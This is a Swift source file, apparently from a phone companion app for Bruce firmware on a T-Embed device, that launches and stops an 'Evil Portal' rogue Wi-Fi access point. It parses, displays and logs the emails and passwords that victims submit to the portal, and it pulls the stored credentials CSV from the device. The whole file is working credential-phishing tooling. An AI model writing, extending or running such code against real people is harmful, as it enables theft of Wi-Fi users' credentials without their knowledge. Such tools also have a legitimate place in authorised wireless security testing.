import Foundation

/// One captured Evil Portal submission (a `portal.cred` event, or a parsed CSV line).
public struct PortalCred: Equatable, Sendable, Identifiable {
    public let id = UUID()
    public var ssid: String
    public var at: Date
    /// Parsed field pairs in order, e.g. [("email","a@b.com"), ("password","hunter2")].
    public var fields: [(String, String)]

    public init(text: String, ssid: String, at: Date = Date()) {
        self.ssid = ssid
        self.at = at
        self.fields = PortalCred.parse(text)
    }

    public init(fields: [(String, String)], ssid: String, at: Date = Date()) {
        self.ssid = ssid; self.at = at; self.fields = fields
    }

    public static func == (l: PortalCred, r: PortalCred) -> Bool { l.id == r.id }

    /// A single-line summary for compact display ("email=a@b.com · password=hunter2").
    public var summary: String { fields.map { "\($0.0)=\($0.1)" }.joined(separator: " · ") }

    /// Parse "key: value, key: value" (Bruce's csvLine) into ordered pairs. Values may contain commas
    /// only when there is a following ", key:" boundary, so split on ", " before a "word:" token.
    static func parse(_ text: String) -> [(String, String)] {
        let trimmed = text.trimmingCharacters(in: .whitespacesAndNewlines)
        if trimmed.isEmpty { return [] }
        var out: [(String, String)] = []
        // Split on newlines or ", " — Bruce joins fields with ", " and never puts a bare ", word:" inside a value.
        let parts = trimmed
            .split(whereSeparator: { $0 == "\n" })
            .flatMap { $0.components(separatedBy: ", ") }
        for part in parts {
            guard let colon = part.firstIndex(of: ":") else {
                if !part.isEmpty { out.append(("", part.trimmingCharacters(in: .whitespaces))) }
                continue
            }
            let key = part[..<colon].trimmingCharacters(in: .whitespaces)
            let val = part[part.index(after: colon)...].trimmingCharacters(in: .whitespaces)
            if !key.isEmpty { out.append((key, val)) }
        }
        return out
    }
}

extension AppModel {
    /// Launch Evil Portal on the device with an AP name chosen here, headlessly (no on-screen pickers).
    /// Captured credentials then stream back as `portal.cred` events and are shown live.
    public func startEvilPortal(ssid: String, template: String? = nil) {
        guard let link = requireLink() else { return }
        let name = ssid.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !name.isEmpty else { showToast("Enter an AP name first"); return }
        guard deviceInfo?.has("portal") == true else {
            showToast("⚠️ This firmware can't launch Evil Portal from the phone — update the T-Embed firmware")
            return
        }
        portalStarting = true
        portalCreds = []
        portalCredsFile = nil
        Task {
            defer { portalStarting = false }
            do {
                _ = try await link.request(Outgoing.portalStart(id: link.makeID(), ssid: name, template: template), timeout: 10)
                portalOn = true
                portalSSID = name
                logActivity("Evil Portal started: \(name)")
            } catch {
                showToast("⚠️ Couldn't start Evil Portal: \(error)")
            }
        }
    }

    public func stopEvilPortal() {
        guard let link = requireLink() else { return }
        Task {
            do {
                _ = try await link.request(Outgoing.portalStop(id: link.makeID()), timeout: 8)
            } catch {
                showToast("⚠️ Couldn't stop Evil Portal: \(error)")
            }
            portalOn = false
        }
    }

    /// Pull the full captured-creds CSV from the device (works even if the live link paused under the
    /// Wi-Fi RAM guard while the portal was up). Parses every line into `portalCreds`.
    @discardableResult
    public func pullPortalCreds() async -> Bool {
        guard let link = requireLink() else { return false }
        var path = portalCredsFile ?? ""
        if path.isEmpty, !portalSSID.isEmpty { path = "/littlefs/BruceEvilCreds/\(portalSSID)_creds.csv" }
        guard !path.isEmpty else {
            showToast("No capture file yet"); return false
        }
        do {
            let data = try await link.getFile(path: path)
            let text = String(decoding: data, as: UTF8.self)
            let separators = CharacterSet(charactersIn: "\r\n")
            let lines: [String] = text.components(separatedBy: separators)
            var parsed: [PortalCred] = []
            for line in lines {
                if line.trimmingCharacters(in: .whitespaces).isEmpty { continue }
                let fields = PortalCred.parse(line)
                if !fields.isEmpty { parsed.append(PortalCred(fields: fields, ssid: portalSSID)) }
            }
            portalCreds = parsed
            logActivity("Pulled \(parsed.count) captured creds from \(portalSSID)")
            if parsed.isEmpty { showToast("No credentials captured yet") }
            return true
        } catch {
            showToast("⚠️ Couldn't pull creds: \(error)")
            return false
        }
    }

    // Event handlers (called from AppModel.handle).
    func onPortalCred(_ c: PortalCred) {
        portalCreds.append(c)
        portalOn = true
        logActivity("Portal capture: \(c.summary)")
    }

    func onPortalState(on: Bool, ssid: String, ip: String, file: String?, released: Bool) {
        portalOn = on
        if !ssid.isEmpty { portalSSID = ssid }
        portalIP = ip
        if let file, !file.isEmpty { portalCredsFile = file }
        portalReleased = on && released
        logActivity(
            on
                ? (released
                    ? "Evil Portal starting: \(ssid) — BLE released for RAM (stop it on the device)"
                    : "Evil Portal up: \(ssid) @ \(ip)")
                : "Evil Portal stopped")
    }
}
